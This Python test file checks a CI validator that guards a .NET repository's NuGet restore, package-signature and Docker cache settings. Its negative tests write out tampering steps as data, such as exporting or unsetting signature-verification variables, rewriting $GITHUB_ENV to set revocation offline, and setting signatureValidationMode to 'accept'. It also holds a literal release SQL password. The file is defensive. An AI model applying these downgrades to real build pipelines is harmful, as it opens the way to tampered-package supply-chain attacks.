from __future__ import annotations

import json
import re
import shutil
import tempfile
import unittest
from pathlib import Path

from tools.ci import validate_nuget_restore_boundary as boundary


REPOSITORY_ROOT = Path(__file__).resolve().parents[3]


class NuGetRestoreBoundaryTests(unittest.TestCase):
    files = (
        "CodingAgent.slnx",
        "Directory.Build.props",
        "NuGet.Config",
        ".dockerignore",
        "Dockerfile",
        "Dockerfile.sandbox",
        "Dockerfile.csi-probe",
        ".github/workflows/production-ci.yml",
        ".github/workflows/release-image.yml",
        ".github/workflows/publish-evaluation-fixture-registry.yml",
    )

    def create_fixture(self, root: Path) -> None:
        for relative in self.files:
            source = REPOSITORY_ROOT / relative
            destination = root / relative
            destination.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(source, destination)
        for project in (REPOSITORY_ROOT / "CodingAgent.slnx").read_text(encoding="utf-8").split('Path="')[1:]:
            relative = Path(project.split('"', 1)[0])
            destination = root / relative
            destination.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(REPOSITORY_ROOT / relative, destination)
            lock = relative.parent / "packages.lock.json"
            shutil.copyfile(REPOSITORY_ROOT / lock, root / lock)

    @staticmethod
    def replace_once(root: Path, relative: str, old: str, new: str) -> None:
        path = root / relative
        source = path.read_text(encoding="utf-8")
        if source.count(old) != 1:
            raise AssertionError(
                f"Mutation precondition failed for {relative}: expected one {old!r}, "
                f"observed {source.count(old)}"
            )
        path.write_text(source.replace(old, new, 1), encoding="utf-8", newline="\n")

    @staticmethod
    def replace_first(
        root: Path,
        relative: str,
        old: str,
        new: str,
        *,
        expected_count: int,
    ) -> None:
        path = root / relative
        source = path.read_text(encoding="utf-8")
        if source.count(old) != expected_count:
            raise AssertionError(
                f"Mutation precondition failed for {relative}: expected {expected_count} occurrences "
                f"of {old!r}, observed {source.count(old)}"
            )
        path.write_text(source.replace(old, new, 1), encoding="utf-8", newline="\n")

    @staticmethod
    def replace_in_job_once(
        root: Path,
        relative: str,
        job_id: str,
        old: str,
        new: str,
    ) -> None:
        path = root / relative
        source = path.read_text(encoding="utf-8")
        jobs_root = re.search(r"(?m)^jobs:\s*$", source)
        if jobs_root is None:
            raise AssertionError(f"Mutation precondition failed for {relative}: missing jobs root")
        jobs_source = source[jobs_root.end() + 1 :]
        headers = list(re.finditer(r"(?m)^  ([A-Za-z0-9_-]+):\s*$", jobs_source))
        jobs: dict[str, str] = {}
        for index, match in enumerate(headers):
            end = headers[index + 1].start() if index + 1 < len(headers) else len(jobs_source)
            jobs[match.group(1)] = jobs_source[match.start() : end]
        if job_id not in jobs:
            raise AssertionError(f"Mutation precondition failed for {relative}: missing job {job_id!r}")
        job = jobs[job_id]
        if job.count(old) != 1:
            raise AssertionError(
                f"Mutation precondition failed for {relative} job {job_id}: expected one {old!r}, "
                f"observed {job.count(old)}"
            )
        mutated_job = job.replace(old, new, 1)
        if source.count(job) != 1:
            raise AssertionError(f"Mutation precondition failed for {relative}: job is not unique")
        path.write_text(source.replace(job, mutated_job, 1), encoding="utf-8", newline="\n")

    def validate_mutation(self, mutation, message: str) -> None:
        with tempfile.TemporaryDirectory() as raw_directory:
            root = Path(raw_directory)
            self.create_fixture(root)
            mutation(root)
            with self.assertRaisesRegex(boundary.NuGetRestoreBoundaryError, message):
                boundary.validate(root)

    def test_repository_passes(self) -> None:
        summary = boundary.validate(REPOSITORY_ROOT)
        self.assertEqual(23, summary.projects)
        self.assertEqual(summary.projects, summary.lock_files)
        self.assertEqual(32, summary.direct_package_declarations)
        self.assertEqual(3, summary.dockerfiles)
        self.assertEqual(3, summary.workflows)
        self.assertEqual(12, summary.restore_commands)
        self.assertEqual(28, summary.implicit_restore_disabled_commands)
        self.assertEqual(10, summary.no_cache_container_builds)
        self.assertEqual(8, summary.isolated_cache_contexts)
        self.assertEqual(1, summary.docker_context_transient_exclusions)
        self.assertEqual(1, summary.docker_context_cache_exclusions)

    def mutate_failure_path_custody_command(self, root: Path, replacement: str) -> None:
        relative = ".github/workflows/production-ci.yml"
        source = (root / relative).read_text(encoding="utf-8")
        marker = "      - name: Run failure-path Linux evaluation artifact custody tests\n"
        self.assertEqual(1, source.count(marker))
        step = source.split(marker, 1)[1].split("\n      - name:", 1)[0]
        token = "          --no-restore\n"
        self.assertEqual(1, step.count(token))
        self.replace_once(root, relative, marker + step, marker + step.replace(token, replacement, 1))

    def test_rejects_failure_path_custody_without_no_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.mutate_failure_path_custody_command(root, ""),
            "must disable implicit restore with exactly one --no-restore argv token",
        )

    def test_rejects_failure_path_custody_restore_enabling_override(self) -> None:
        self.validate_mutation(
            lambda root: self.mutate_failure_path_custody_command(
                root, "          --no-restore\n          -p:Restore=true\n"
            ),
            "restore-enabling override",
        )

    def test_rejects_missing_canonical_docker_context_transient_exclusion(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".dockerignore",
                ".tmp-*",
                ".tmp-*/*",
            ),
            "must contain exactly one exact",
        )

    def test_rejects_indented_docker_context_transient_exclusion(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".dockerignore",
                ".tmp-*",
                " .tmp-*",
            ),
            "must contain exactly one exact",
        )

    def test_rejects_duplicate_canonical_docker_context_transient_exclusion(self) -> None:
        def mutate(root: Path) -> None:
            path = root / ".dockerignore"
            source = path.read_text(encoding="utf-8")
            path.write_text(
                source + ".tmp-*\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(
            mutate,
            "must contain exactly one exact",
        )

    def test_rejects_noncanonical_docker_context_transient_reinclude(self) -> None:
        def mutate(root: Path) -> None:
            path = root / ".dockerignore"
            source = path.read_text(encoding="utf-8")
            path.write_text(
                source + "!.tmp-*\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "non-canonical transient workspace rule")

    def test_rejects_broad_negation_between_transient_and_cache_exclusions(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".dockerignore",
                ".tmp-*\n.coding-agent-nuget-*",
                ".tmp-*\n!**\n.coding-agent-nuget-*",
            ),
            "adjacent canonical pair",
        )

    def test_rejects_reversed_transient_and_cache_exclusion_order(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".dockerignore",
                ".tmp-*\n.coding-agent-nuget-*",
                ".coding-agent-nuget-*\n.tmp-*",
            ),
            "adjacent canonical pair",
        )

    def test_rejects_missing_canonical_docker_context_cache_exclusion(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".dockerignore",
                ".coding-agent-nuget-*",
                ".coding-agent-nuget-*/*",
            ),
            "must contain exactly one exact",
        )

    def test_rejects_duplicate_canonical_docker_context_cache_exclusion(self) -> None:
        def mutate(root: Path) -> None:
            path = root / ".dockerignore"
            source = path.read_text(encoding="utf-8")
            path.write_text(
                source + ".coding-agent-nuget-*\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "must contain exactly one exact")

    def test_rejects_later_negation_that_can_reinclude_docker_context_cache(self) -> None:
        def mutate(root: Path) -> None:
            path = root / ".dockerignore"
            source = path.read_text(encoding="utf-8")
            path.write_text(
                source + "!.coding-agent-nuget-*\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "non-canonical NuGet cache rule")

    def test_rejects_later_broad_negation_after_docker_context_cache_exclusion(self) -> None:
        def mutate(root: Path) -> None:
            path = root / ".dockerignore"
            source = path.read_text(encoding="utf-8")
            path.write_text(
                source + "!**\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "later negation")

    def test_accepts_later_positive_docker_context_exclusions(self) -> None:
        with tempfile.TemporaryDirectory() as raw_directory:
            root = Path(raw_directory)
            self.create_fixture(root)
            path = root / ".dockerignore"
            path.write_text(
                path.read_text(encoding="utf-8") + "**/App_Data\n**/App_Data/**\n",
                encoding="utf-8",
                newline="\n",
            )
            summary = boundary.validate(root)
            self.assertEqual(1, summary.docker_context_transient_exclusions)
            self.assertEqual(1, summary.docker_context_cache_exclusions)

    def test_rejects_dockerfile_specific_ignore_override(self) -> None:
        def mutate(root: Path) -> None:
            (root / "Dockerfile.sandbox.dockerignore").write_text(
                "**\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "Dockerfile-specific ignore files are forbidden")

    def test_accepts_comment_after_final_active_docker_context_cache_exclusion(self) -> None:
        with tempfile.TemporaryDirectory() as raw_directory:
            root = Path(raw_directory)
            self.create_fixture(root)
            path = root / ".dockerignore"
            path.write_text(
                path.read_text(encoding="utf-8") + "# inert post-rule comment\n",
                encoding="utf-8",
                newline="\n",
            )
            summary = boundary.validate(root)
            self.assertEqual(1, summary.docker_context_transient_exclusions)
            self.assertEqual(1, summary.docker_context_cache_exclusions)

    def test_rejects_build_push_action_non_root_context(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          context: .",
                "          context: ${{ github.workspace }}",
                expected_count=4,
            ),
            "must declare exactly one literal repository-root context",
        )

    def test_rejects_build_push_action_nested_dockerfile(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          file: Dockerfile\n",
                "          file: deploy/Dockerfile\n",
                expected_count=2,
            ),
            "must declare exactly one literal root-level Dockerfile name",
        )

    def test_rejects_build_push_action_additional_named_contexts(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          context: .\n",
                "          context: .\n          build-contexts: cache=.coding-agent-nuget-shadow\n",
                expected_count=4,
            ),
            "must not declare additional named build-contexts",
        )

    def test_rejects_cli_docker_build_non_root_context(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "            --tag \"${sandbox_tag}\" \\\n            .",
                "            --tag \"${sandbox_tag}\" \\\n            \"${GITHUB_WORKSPACE}\"",
            ),
            "must end with exactly one literal repository-root context",
        )

    def test_rejects_cli_docker_build_nested_dockerfile(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "            --file Dockerfile.sandbox \\\n",
                "            --file deploy/Dockerfile.sandbox \\\n",
            ),
            "may use at most one literal root-level Dockerfile name",
        )

    def test_rejects_cli_docker_build_attached_nested_dockerfile(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "            --file Dockerfile.sandbox \\\n",
                "            -fdeploy/Dockerfile.sandbox \\\n",
            ),
            "may use at most one literal root-level Dockerfile name",
        )

    def test_rejects_cli_docker_build_without_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "          docker build \\\n            --no-cache \\\n            --file Dockerfile.sandbox \\\n",
                "          docker build \\\n            --file Dockerfile.sandbox \\\n",
            ),
            "docker build must use exactly one literal --no-cache",
        )

    def test_rejects_cli_docker_build_with_false_no_cache_assignment(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "            --no-cache \\\n            --file Dockerfile.sandbox",
                "            --no-cache=false \\\n            --file Dockerfile.sandbox",
            ),
            "docker build must use exactly one literal --no-cache",
        )

    def test_rejects_cli_docker_build_with_duplicate_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "            --no-cache \\\n            --file Dockerfile.sandbox",
                "            --no-cache --no-cache \\\n            --file Dockerfile.sandbox",
            ),
            "docker build must use exactly one literal --no-cache",
        )

    def test_rejects_build_push_action_without_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          build-args: |",
                expected_count=4,
            ),
            "docker/build-push-action must declare exactly one literal no-cache: true",
        )

    def test_rejects_build_push_action_with_false_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          no-cache: false\n          build-args: |",
                expected_count=4,
            ),
            "docker/build-push-action must declare exactly one literal no-cache: true",
        )

    def test_rejects_build_push_action_with_expression_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          no-cache: ${{ always() }}\n          build-args: |",
                expected_count=4,
            ),
            "docker/build-push-action must declare exactly one literal no-cache: true",
        )

    def test_rejects_build_push_action_with_quoted_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          no-cache: \"true\"\n          build-args: |",
                expected_count=4,
            ),
            "docker/build-push-action must declare exactly one literal no-cache: true",
        )

    def test_rejects_build_push_action_no_cache_outside_with_block(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "        with:\n          builder: ${{ steps.buildx-primary.outputs.name }}",
                "        env:\n          no-cache: true\n        with:\n          builder: ${{ steps.buildx-primary.outputs.name }}",
                expected_count=2,
            ) or self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          build-args: |",
                expected_count=4,
            ),
            "inside its unique with block",
        )

    def test_rejects_build_push_action_with_duplicate_no_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_first(
                root,
                ".github/workflows/release-image.yml",
                "          no-cache: true\n          build-args: |",
                "          no-cache: true\n          no-cache: true\n          build-args: |",
                expected_count=4,
            ),
            "docker/build-push-action must declare exactly one literal no-cache: true",
        )

    def test_rejects_alternate_workflow_container_builder(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "          docker build \\\n            --no-cache \\\n            --file Dockerfile.sandbox",
                "          docker buildx bake unsafe-target\n"
                "          docker build \\\n            --no-cache \\\n            --file Dockerfile.sandbox",
            ),
            "forbidden alternate container builder 'docker buildx bake'",
        )

    def test_rejects_workflow_missing_signature_verification_runtime_control(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                '  DOTNET_NUGET_SIGNATURE_VERIFICATION: "true"\n',
                "",
            ),
            "top-level env must begin",
        )

    def test_rejects_workflow_missing_online_revocation_runtime_control(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/release-image.yml",
                "  NUGET_CERT_REVOCATION_MODE: online\n",
                "",
            ),
            "top-level env must begin",
        )

    def test_rejects_workflow_disabled_signature_verification(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                'DOTNET_NUGET_SIGNATURE_VERIFICATION: "true"',
                'DOTNET_NUGET_SIGNATURE_VERIFICATION: "false"',
            ),
            "top-level env must begin",
        )

    def test_rejects_workflow_offline_revocation_mode(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "NUGET_CERT_REVOCATION_MODE: online",
                "NUGET_CERT_REVOCATION_MODE: offline",
            ),
            "top-level env must begin",
        )

    def test_rejects_workflow_step_shadowing_signature_runtime_controls(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "      - name: Restore\n",
                "      - name: Restore\n"
                "        env:\n"
                '          DOTNET_NUGET_SIGNATURE_VERIFICATION: "false"\n'
                "          NUGET_CERT_REVOCATION_MODE: offline\n",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_workflow_job_shadowing_signature_runtime_controls(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/release-image.yml",
                '      SQL_SA_PASSWORD: "CodingAgent_Release_2026!Only"\n',
                '      SQL_SA_PASSWORD: "CodingAgent_Release_2026!Only"\n'
                '      DOTNET_NUGET_SIGNATURE_VERIFICATION: "false"\n'
                "      NUGET_CERT_REVOCATION_MODE: offline\n",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_workflow_shell_override_of_signature_runtime_controls(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "        run: dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "        run: |\n"
                "          export DOTNET_NUGET_SIGNATURE_VERIFICATION=false\n"
                "          export NUGET_CERT_REVOCATION_MODE=offline\n"
                "          dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_workflow_github_env_downgrade(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "        run: python3 tools/ci/validate_nuget_restore_boundary.py .",
                "        run: |\n"
                "          echo 'DOTNET_NUGET_SIGNATURE_VERIFICATION=false' >> \"$GITHUB_ENV\"\n"
                "          echo 'NUGET_CERT_REVOCATION_MODE=offline' >> \"$GITHUB_ENV\"\n"
                "          python3 tools/ci/validate_nuget_restore_boundary.py .",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_workflow_unset_of_signature_runtime_control(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "        run: dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "        run: |\n"
                "          unset DOTNET_NUGET_SIGNATURE_VERIFICATION\n"
                "          dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_docker_missing_signature_verification_runtime_control(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "ENV DOTNET_NUGET_SIGNATURE_VERIFICATION=true \\\n",
                "",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_missing_online_revocation_runtime_control(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.sandbox",
                "    NUGET_CERT_REVOCATION_MODE=online \\\n",
                "",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_disabled_signature_verification(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile",
                "DOTNET_NUGET_SIGNATURE_VERIFICATION=true",
                "DOTNET_NUGET_SIGNATURE_VERIFICATION=false",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_offline_revocation_mode(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "NUGET_CERT_REVOCATION_MODE=online",
                "NUGET_CERT_REVOCATION_MODE=offline",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_signature_runtime_controls_after_restore(self) -> None:
        def mutate(root: Path) -> None:
            path = root / "Dockerfile.csi-probe"
            source = path.read_text(encoding="utf-8")
            block = (
                "ENV DOTNET_NUGET_SIGNATURE_VERIFICATION=true \\\n"
                "    NUGET_CERT_REVOCATION_MODE=online \\\n"
                "    NUGET_PACKAGES=/tmp/coding-agent-nuget/packages \\\n"
                "    NUGET_HTTP_CACHE_PATH=/tmp/coding-agent-nuget/http-cache\n"
            )
            restore = (
                "    && dotnet restore tools/CodingAgent.CsiProbe/CodingAgent.CsiProbe.csproj "
                "--nologo --configfile NuGet.Config --locked-mode --no-http-cache\n"
            )
            if source.count(block) != 1 or source.count(restore) != 1:
                raise AssertionError("Docker runtime-control move mutation precondition failed.")
            source = source.replace(block, "", 1).replace(restore, restore + block, 1)
            path.write_text(source, encoding="utf-8", newline="\n")

        self.validate_mutation(mutate, "canonical Docker ENV block")

    def test_rejects_docker_inline_signature_runtime_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "    && dotnet restore tools/CodingAgent.CsiProbe/CodingAgent.CsiProbe.csproj",
                "    && DOTNET_NUGET_SIGNATURE_VERIFICATION=false "
                "NUGET_CERT_REVOCATION_MODE=offline dotnet restore "
                "tools/CodingAgent.CsiProbe/CodingAgent.CsiProbe.csproj",
            ),
            "DOTNET_NUGET_SIGNATURE_VERIFICATION.*exactly once",
        )

    def test_rejects_docker_duplicate_signature_runtime_block(self) -> None:
        block = (
            "ENV DOTNET_NUGET_SIGNATURE_VERIFICATION=true \\\n"
            "    NUGET_CERT_REVOCATION_MODE=online \\\n"
            "    NUGET_PACKAGES=/tmp/coding-agent-nuget/packages \\\n"
            "    NUGET_HTTP_CACHE_PATH=/tmp/coding-agent-nuget/http-cache\n"
        )
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.sandbox",
                block,
                block + block,
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_workflow_missing_isolated_global_packages_path(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "      NUGET_PACKAGES: ${{ github.workspace }}/.coding-agent-nuget-${{ github.run_id }}-${{ github.run_attempt }}-test-build-scan/packages\n",
                "",
            ),
            "isolated NuGet cache declarations|must pin NUGET_PACKAGES",
        )

    def test_rejects_workflow_alternate_http_cache_path(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/release-image.yml",
                "-quality-gate/http-cache",
                "-quality-gate/shared-http-cache",
            ),
            "must pin NUGET_PACKAGES and NUGET_HTTP_CACHE_PATH",
        )

    def test_rejects_workflow_step_shadowing_isolated_cache_path(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "      - name: Restore\n",
                "      - name: Restore\n"
                "        env:\n"
                "          NUGET_PACKAGES: /tmp/ambient-packages\n",
            ),
            "isolated NuGet cache declarations",
        )

    def test_rejects_workflow_github_env_cache_rewrite(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "        run: python3 tools/ci/validate_nuget_restore_boundary.py .",
                "        run: |\n"
                "          echo 'NUGET_PACKAGES=/tmp/ambient' >> \"$GITHUB_ENV\"\n"
                "          python3 tools/ci/validate_nuget_restore_boundary.py .",
            ),
            "must not shadow, assign, unset, or rewrite NUGET_PACKAGES",
        )

    def test_rejects_workflow_missing_fresh_cache_preflight(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                boundary.WORKFLOW_FRESH_CACHE_STEP_JOB_DEFAULT + "\n\n",
                "",
            ),
            "fresh NuGet cache preflight",
        )

    def test_rejects_hardened_job_default_cache_preflight_startup_boundary_drift(self) -> None:
        for old, new in (
            (
                "    defaults:\n      run:\n        shell: /usr/bin/bash --noprofile --norc -euo pipefail {0}\n",
                "",
            ),
            (
                "        shell: /usr/bin/bash --noprofile --norc -euo pipefail {0}\n",
                "        shell: /usr/bin/bash -e {0}\n",
            ),
            ('      BASH_ENV: ""\n', "      BASH_ENV: /tmp/ambient-bash-env\n"),
            ('      ENV: ""\n', "      ENV: /tmp/ambient-sh-env\n"),
        ):
            with self.subTest(new=new):
                self.validate_mutation(
                    lambda root, old=old, new=new: self.replace_in_job_once(
                        root,
                        ".github/workflows/production-ci.yml",
                        "codeql-analysis",
                        old,
                        new,
                    ),
                    "fresh NuGet cache preflight",
                )

    def test_rejects_explicit_step_shell_override_when_job_defaults_are_declared(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "codeql-analysis",
                boundary.WORKFLOW_FRESH_CACHE_STEP_JOB_DEFAULT + "\n\n",
                boundary.WORKFLOW_FRESH_CACHE_STEP + "\n\n",
            ),
            "fresh NuGet cache preflight",
        )
    def test_rejects_workflow_preflight_without_dangling_link_check(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                '          if [[ -e "${cache_root}" || -L "${cache_root}" ]]; then',
                '          if [[ -e "${cache_root}" ]]; then',
            ),
            "fresh NuGet cache preflight",
        )

    def test_rejects_restore_without_no_http_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                " --no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "exactly one literal --no-http-cache",
        )

    def test_rejects_restore_false_no_http_cache_assignment(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "--no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "--no-http-cache=false\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "exactly one literal --no-http-cache",
        )

    def test_rejects_restore_duplicate_no_http_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "--no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "--no-http-cache --no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "exactly one literal --no-http-cache",
        )

    def test_rejects_restore_quoted_no_http_cache(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "--no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "\"--no-http-cache\"\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "exactly one literal --no-http-cache",
        )

    def test_rejects_restore_packages_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "--no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "--no-http-cache --packages /tmp/ambient\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "forbidden restore override.*--packages",
        )

    def test_rejects_restore_packages_path_property_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "--no-http-cache\n\n      - name: Audit NuGet vulnerabilities",
                "--no-http-cache -p:RestorePackagesPath=/tmp/ambient\n\n      - name: Audit NuGet vulnerabilities",
            ),
            "forbidden restore override.*restorepackagespath",
        )

    def test_rejects_docker_missing_isolated_cache_env(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.sandbox",
                "    NUGET_PACKAGES=/tmp/coding-agent-nuget/packages \\\n",
                "",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_alternate_isolated_cache_path(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "NUGET_HTTP_CACHE_PATH=/tmp/coding-agent-nuget/http-cache",
                "NUGET_HTTP_CACHE_PATH=/root/.local/share/NuGet/http-cache",
            ),
            "canonical Docker ENV block",
        )

    def test_rejects_docker_preflight_without_dangling_link_check(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "    && test ! -L /tmp/coding-agent-nuget \\\n",
                "",
            ),
            "prove the isolated /tmp/coding-agent-nuget root absent",
        )

    def test_rejects_docker_nuget_cache_mount(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.sandbox",
                "RUN test ! -e /tmp/coding-agent-nuget \\\n",
                "RUN --mount=type=cache,target=/tmp/ambient true\n"
                "RUN test ! -e /tmp/coding-agent-nuget \\\n",
            ),
            "must not use Docker cache mounts",
        )

    def test_rejects_docker_duplicate_cache_assignment(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "WORKDIR /src\n",
                "ENV NUGET_PACKAGES=/tmp/ambient-packages\nWORKDIR /src\n",
            ),
            "must assign NUGET_PACKAGES exactly once",
        )

    def test_rejects_missing_signature_validation_config(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '  <config>\n    <clear />\n    <add key="signatureValidationMode" value="require" />\n  </config>\n',
                "",
            ),
            "exactly one <config>",
        )

    def test_rejects_signature_validation_accept_mode(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                'key="signatureValidationMode" value="require"',
                'key="signatureValidationMode" value="accept"',
            ),
            "signatureValidationMode must be exactly require",
        )

    def test_rejects_duplicate_signature_validation_setting(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '    <add key="signatureValidationMode" value="require" />',
                '    <add key="signatureValidationMode" value="require" />\n    <add key="signatureValidationMode" value="require" />',
            ),
            "require package signatures exactly once",
        )

    def test_rejects_missing_trusted_signers(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
